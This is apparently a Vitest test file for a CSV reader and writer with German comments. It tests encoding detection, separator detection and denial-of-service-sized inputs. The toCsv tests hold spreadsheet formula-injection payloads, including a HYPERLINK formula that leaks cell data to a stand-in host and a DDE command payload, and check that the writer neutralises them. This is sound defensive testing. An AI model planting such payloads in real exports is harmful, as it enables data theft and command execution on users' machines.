import { describe, expect, it } from "vitest";
import { cpuTime } from "./cpu-time";
import { decodeText, detectSeparator, parseCsv, toCsv } from "./csv";

describe("decodeText", () => {
  it("reads UTF-8 and drops the BOM", () => {
    const bytes = new Uint8Array([0xef, 0xbb, 0xbf, ...new TextEncoder().encode("Müller")]);
    expect(decodeText(bytes)).toBe("Müller");
  });

  it("falls back to Windows-1252, as Excel saves in Germany", () => {
    expect(decodeText(new Uint8Array([0x4d, 0xfc, 0x6c, 0x6c, 0x65, 0x72, 0x80]))).toBe("Müller€");
  });

  it("reads UTF-16 with its BOM, as LibreOffice and Excel save Unicode", () => {
    const text = "Vorname\tNachname\r\nJürgen\tGroß €";
    const le = [
      0xff,
      0xfe,
      ...[...text].flatMap((c) => [c.charCodeAt(0) & 0xff, c.charCodeAt(0) >> 8]),
    ];
    const be = [
      0xfe,
      0xff,
      ...[...text].flatMap((c) => [c.charCodeAt(0) >> 8, c.charCodeAt(0) & 0xff]),
    ];
    expect(decodeText(new Uint8Array(le))).toBe(text);
    expect(decodeText(new Uint8Array(be))).toBe(text);
  });
});

describe("detectSeparator", () => {
  it("takes the separator of the first line, outside quotes", () => {
    expect(detectSeparator("Vorname;Nachname;Ort\nA,B;C;D")).toBe(";");
    expect(detectSeparator('"Last; Name",First Name,E-mail Address\n')).toBe(",");
    expect(detectSeparator("a\tb\tc")).toBe("\t");
  });
  it("skips separators in quotes, even across a line break", () => {
    expect(detectSeparator('"a;b\nc;d",e\nf;g;h')).toBe(",");
  });
  it("ends the first line at a lone carriage return", () => {
    expect(detectSeparator("a,b\rc;d;e")).toBe(",");
  });
  it("prefers the earlier separator on a tie: ';', then ',', then tab", () => {
    expect(detectSeparator("a,b;c")).toBe(";");
    expect(detectSeparator("a\tb,c")).toBe(",");
    expect(detectSeparator("abc")).toBe(";");
  });
  // Angriff: eine erste Zeile mit mehr Trennzeichen, als ein Array Einträge fasst (2^27 in V8).
  // Zählen über `split` beendet dort den Prozess.
  it("counts more separators in the first line than an array can hold", () => {
    expect(detectSeparator(`${";".repeat(2 ** 27 + 1)}\na,b`)).toBe(";");
  }, 60_000);

  // `parseCsv` erkennt das Trennzeichen bei jedem Aufruf ohne eigenes. Gelesen wird nur die erste
  // Zeile; liest die Erkennung die ganze Datei, kostet jede große Datei sie ein zweites Mal.
  // Geprüft wird das Verhältnis der CPU-Zeit: Die Datei hinter der Kopfzeile ist zehntausendmal so
  // lang, die Erkennung darf dadurch nicht spürbar länger brauchen (gemessen etwa gleich, beim
  // Lesen der ganzen Datei über das Hundertfache).
  it("reads only the first line, however long the file behind it", () => {
    const header = `${Array.from({ length: 1000 }, (_, i) => `"Feld; ${i}"`).join(",")}\r\n`;
    const file = (rows: number) => header + '"Weber; Jonas";"a""b"\r\n'.repeat(rows);
    const [small, large] = [file(10), file(100_000)];
    expect(detectSeparator(large)).toBe(",");
    const detect = (text: string) => () => Array.from({ length: 20 }, () => detectSeparator(text));
    expect(cpuTime(detect(large)) / cpuTime(detect(small))).toBeLessThan(10);
  }, 30_000);

  it("reads a first line with millions of doubled quotes", () => {
    expect(detectSeparator(`"${'""'.repeat(10_000_000)}",x\ny;z;w`)).toBe(",");
    // 20 Mio. Zeichen brauchen allein etwa 2 s; auf einem ausgelasteten Runner mehr als die 5 s von Vitest.
  }, 30_000);
});

describe("parseCsv", () => {
  it("reads quoted fields with separators, quotes and line breaks", () => {
    const text = 'Name;Notiz\r\n"Weber; Jonas";"sagt ""Moin""\r\nund tschüss"\r\n\r\nAnna;\r\n';
    expect(parseCsv(text)).toEqual([
      ["Name", "Notiz"],
      ["Weber; Jonas", 'sagt "Moin"\r\nund tschüss'],
      ["Anna", ""],
    ]);
  });

  it("keeps the last row without a final line break", () => {
    expect(parseCsv("a,b\n1,2")).toEqual([
      ["a", "b"],
      ["1", "2"],
    ]);
  });

  it("reads quotes in the middle of a field and an unclosed quote up to the end", () => {
    expect(parseCsv('ab"c,d"e,f\rg', ",")).toEqual([["abc,de", "f"], ["g"]]);
    expect(parseCsv('a,"b\nc ""x""', ",")).toEqual([["a", 'b\nc "x"']]);
    expect(parseCsv('a,"x""', ",")).toEqual([["a", 'x"']]);
  });

  it("leaves out empty rows, also those of separators only", () => {
    expect(parseCsv("a;b\n;\n1;2\n")).toEqual([
      ["a", "b"],
      ["1", "2"],
    ]);
  });

  it("lets a line break as separator take precedence, CRLF still ending the row", () => {
    expect(parseCsv("a\nb\r\nc", "\n")).toEqual([["a", "b"], ["c"]]);
    expect(parseCsv("a\rb\r\nc", "\r")).toEqual([["a", "b", ""], ["c"]]);
  });

  it("never splits at a separator of more or less than one character, or at a quote", () => {
    expect(parseCsv("a;;b;c\nd", ";;")).toEqual([["a;;b;c"], ["d"]]);
    expect(parseCsv("a,b\nc", "")).toEqual([["a,b"], ["c"]]);
    expect(parseCsv('a"b"c,d', '"')).toEqual([["abc,d"]]);
  });

  // Der Leser hält per regulärem Ausdruck am Trennzeichen; eines mit Sonderbedeutung dort trennt
  // trotzdem wie jedes andere.
  it("splits at a separator that means something in a regular expression", () => {
    expect(parseCsv("a]b\nc]d", "]")).toEqual([
      ["a", "b"],
      ["c", "d"],
    ]);
    expect(parseCsv("a\\b\\c", "\\")).toEqual([["a", "b", "c"]]);
    expect(parseCsv("a^b-c", "^")).toEqual([["a", "b-c"]]);
  });

  it("leaves out rows of whitespace only", () => {
    expect(parseCsv("a;b\n ;\t\n1;2", ";")).toEqual([
      ["a", "b"],
      ["1", "2"],
    ]);
  });

  // Angriff: eine Datei nur aus Zeilenumbrüchen. Ein `split` über die ganze Datei gibt je
  // Zeilenumbruch zwei Einträge, und ab 2^27 Einträgen in einem Array beendet V8 den Prozess.
  it("reads a file of 68 million line breaks", () => {
    expect(parseCsv("\n".repeat(68_000_000), ";")).toEqual([]);
  }, 60_000);

  // Lange Dateien aus einem Muster von 11, 13 und 3 Zeichen: Jede Zeile kommt gleich heraus, wo
  // auch immer sie in der Datei steht, mit `""`, `\r\n` und Anführungs- und Trennzeichen
  // nebeneinander.
  it("reads every row of a long file alike", () => {
    const quoted = parseCsv('"a""b",c\r\n'.repeat(200_000));
    expect(quoted.length).toBe(200_000);
    expect(quoted.filter((row) => row.join("|") !== 'a"b|c')).toEqual([]);
    const mixed = parseCsv('xx;"y;\n""";z\r'.repeat(100_000));
    expect(mixed.length).toBe(100_000);
    expect(mixed.filter((row) => row.join("|") !== 'xx|y;\n"|z')).toEqual([]);
    // Mit dem Zeilenumbruch als Trennzeichen beendet `\r\n` die Zeile; getrennt gelesen gäbe es
    // ein Feld mehr.
    const lines = parseCsv("a\r\n".repeat(100_000), "\n");
    expect(lines.length).toBe(100_000);
    expect(lines.filter((row) => row.join("|") !== "a")).toEqual([]);
  });

  it("reads a field with millions of doubled quotes", () => {
    expect(parseCsv(`"${'""'.repeat(10_000_000)}"`, ",")).toEqual([['"'.repeat(10_000_000)]]);
    // Wie oben: großes Feld, Zeitlimit für ausgelastete Runner.
  }, 30_000);
});

describe("toCsv", () => {
  it("writes what parseCsv reads, with a BOM for Excel", () => {
    const rows = [
      ["Name", "Notiz"],
      ["Weber; Jonas", 'sagt "Moin",\r\nund tschüss'],
      ["Ümit", ""],
    ];
    const text = toCsv(rows, ";");
    expect(text.startsWith("\uFEFF")).toBe(true);
    expect(parseCsv(decodeText(new TextEncoder().encode(text)))).toEqual(rows);
    expect(parseCsv(toCsv(rows, ",").slice(1))).toEqual(rows);
  });

  // Angriff: Ein Name, den eine andere Person gewählt hat, wird in der Tabelle zur Formel.
  it.each([
    '=HYPERLINK("https://boese.test?x="&A1,"klick")',
    "+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(A1)",
    " =1+1",
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
    "\u00a0=1+1",
    "＝1+1",
    "＋1",
    "－1",
    "＠SUM(A1)",
  ])("keeps %j text", (attack) => {
    const [[first, second]] = parseCsv(toCsv([["x", attack]], ";").slice(1)) as [string[]];
    expect([first, second]).toEqual(["x", `'${attack}`]);
  });

  it("leaves what is no formula as it is", () => {
    expect(toCsv([["a=b", "1-2", "anna@firma.de"]], ",")).toBe(
      '\uFEFF"a=b","1-2","anna@firma.de"\r\n',
    );
  });
});
